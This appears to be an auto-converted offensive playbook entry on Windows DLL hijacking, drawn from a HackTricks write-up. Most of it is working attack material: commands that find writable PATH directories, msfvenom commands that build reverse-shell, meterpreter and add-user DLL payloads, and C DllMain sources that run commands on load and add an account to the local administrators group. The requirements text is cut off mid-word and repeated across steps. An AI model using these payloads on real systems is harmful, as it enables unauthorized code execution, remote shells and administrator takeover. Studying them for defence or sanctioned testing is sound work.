---
id: challenge-dll-hijacking-74267b
name: Dll Hijacking
description: DLL Hijacking involves manipulating a trusted application into loading a malicious DLL. This term encompasses several tactics like DLL Spoofing, Injection, and Side-Loading. It's mainly utilized for code execution, achieving persistence, and, less commonly, privilege escalation. Despite the focus on escalation here, the method of hijacking remains consistent across objectives.
category: forensics
triggers: [dll hijacking, registry_analysis, unknown, dll, hijacking]
tools: [file]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-44186e5bed91
source_type: challenge
version: 1.0.0
level: technique
depends_on: [forensics-category-overview]
references: [skill:forensics-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Dll Hijacking

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-44186e5bed91.json` (`TECH-2AD1E8388F80EAE4`)
**Source validation:** `imported`

## When to use

- Dll Hijacking
- registry_analysis
- Unknown

## Steps

### 1. Escalating Privileges

Requirements: Identify a process that operates or will operate under different privileges (horizontal or lateral movement), which is lacking a DLL. Ensure write access is available for any directory in which the DLL will be searched for. This location might be the directory of the executable or a directory within the system path. Yeah, the requisites are complicated to find as by default it's kind of weird to find a privileged executable missing a dll and it's even more weird to have write permi

```bash
accesschk.exe -dqv "C:\Python27"
icacls "C:\Python27"
```

### 2. Escalating Privileges (command 2)

Requirements: Identify a process that operates or will operate under different privileges (horizontal or lateral movement), which is lacking a DLL. Ensure write access is available for any directory in which the DLL will be searched for. This location might be the directory of the executable or a directory within the system path. Yeah, the requisites are complicated to find as by default it's kind of weird to find a privileged executable missing a dll and it's even more weird to have write permi

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

### 3. Escalating Privileges (command 3)

Requirements: Identify a process that operates or will operate under different privileges (horizontal or lateral movement), which is lacking a DLL. Ensure write access is available for any directory in which the DLL will be searched for. This location might be the directory of the executable or a directory within the system path. Yeah, the requisites are complicated to find as by default it's kind of weird to find a privileged executable missing a dll and it's even more weird to have write permi

```bash
dumpbin /imports C:\path\Tools\putty\Putty.exe
dumpbin /export /path/file.dll
```

### 4. **Meterpreter**

Get rev shell (x64): Get a meterpreter (x86): Create a user (x86 I didn't see a x64 version):

```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST={target_ip} LPORT=4444 -f dll -o msf.dll
```

### 5. **Meterpreter** (command 2)

Get rev shell (x64): Get a meterpreter (x86): Create a user (x86 I didn't see a x64 version):

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST={target_ip} LPORT=4444 -f dll -o msf.dll
```

### 6. **Meterpreter** (command 3)

Get rev shell (x64): Get a meterpreter (x86): Create a user (x86 I didn't see a x64 version): Documented artifact: msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll

### 7. Your own

Note that in several cases the Dll that you compile must export several functions that are going to be loaded by the victim process, if these functions doesn't exist the binary won't be able to load them and the exploit will fail.

```bash
// Tested in Win10
// i686-w64-mingw32-g++ dll.c -lws2_32 -o srrstr.dll -shared
#include 
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    switch(dwReason){
        case DLL_PROCESS_ATTACH:
            system("whoami > C:\\users\\username\\whoami.txt");
            WinExec("calc.exe", 0); //This doesn't accept redirections like system
            break;
        case DLL_PROCESS_DETACH:
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
    }
    return TRUE;
}
```

### 8. Your own (command 2)

Note that in several cases the Dll that you compile must export several functions that are going to be loaded by the victim process, if these functions doesn't exist the binary won't be able to load them and the exploit will fail.

```bash
// For x64 compile with: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
// For x86 compile with: i686-w64-mingw32-gcc windows_dll.c -shared -o output.dll

#include 
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

### 9. Your own (command 3)

Note that in several cases the Dll that you compile must export several functions that are going to be loaded by the victim process, if these functions doesn't exist the binary won't be able to load them and the exploit will fail.

```bash
//x86_64-w64-mingw32-g++ -c -DBUILDING_EXAMPLE_DLL main.cpp
//x86_64-w64-mingw32-g++ -shared -o main.dll main.o -Wl,--out-implib,main.a

#include 

int owned()
{
  WinExec("cmd.exe /c net user cybervaca Password01 ; net localgroup administrators cybervaca /add", 0);
  exit(0);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL,DWORD fdwReason, LPVOID lpvReserved)
{
  owned();
  return 0;
}
```

## Placeholders to review

`LHOST`, `LPORT`, `BOOL`, `WINAPI`, `HANDLE`, `DWORD`, `LPVOID`, `DLL_PROCESS_ATTACH`, `DLL_PROCESS_DETACH`, `DLL_THREAD_ATTACH`, `DLL_THREAD_DETACH`, `TRUE`, `DBUILDING_EXAMPLE_DLL`, `HINSTANCE`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
